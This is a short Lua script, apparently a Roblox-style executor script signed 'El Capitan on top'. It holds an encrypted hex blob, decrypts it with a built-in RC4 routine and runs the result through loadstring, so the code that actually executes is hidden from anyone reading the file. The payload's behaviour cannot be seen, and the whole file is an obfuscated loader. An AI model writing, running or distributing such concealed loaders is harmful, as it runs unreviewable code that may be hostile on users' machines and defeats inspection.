--[[ ⚓ El Capitan on top ]]
local k="1c5d5b861f8f245506fd1f4233ebccbc25311b3d49b531eab658416220244992"
local d="6cd1f55dddfeb33cca84006355d6c3860fb4e8d817832191b1bbebcdf27993fc47ddfd8ea29c2a69fba659f266a4e8c2232948863b2a90a515fb76ea139cdc863e6ab04364db92427ecd8e31897f6fbef3e605337081bb1c16c0342adaeddb41b912cf79e058621502a02ce107cf0f6622297e354565f23d4f12cfecccb7d67454a2859724bd3127046bdffb83bf518e12a9a28e8f76a357c8bc3e8f43f55d9d854173010171b3ed79491e4cf3ade3d8bd41a3034a71d3aa94d0c32102a64590863cf88b5f08c83811b24d12aa62b69a2408615b2b2857d9521b3373f516f77fb59fe3943a5f54eca5a9f540595196baad6601c13c35a224d493b703150f7f335741ea939c9f8f729b0ec293be3085a137ad36822cf99f065a01ad230c9c4dc5878879e226dbbe3e4bc5e2cf9fb72454c4ed8d7c7148f935a2c3769833bb652ca7cad6cdaeff9281551534641e8051ab91c71df5e57ce440eff7c556a3c437f07e559d9ffd4cc0fb2913b0fc8840e857157cc3a73c2b56c0cb2217a823d476a51ead21e66a8b534145d369ad9deddb3c616347c212e39150a310ae190281e81e6386555dea316f8325dabbec536f88de018d254b4079a9908da5bdb64dba3734f3321b9557b6802c3dce9a48ba3887f06c60a88a496f9c40d2807beed920e209165783"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
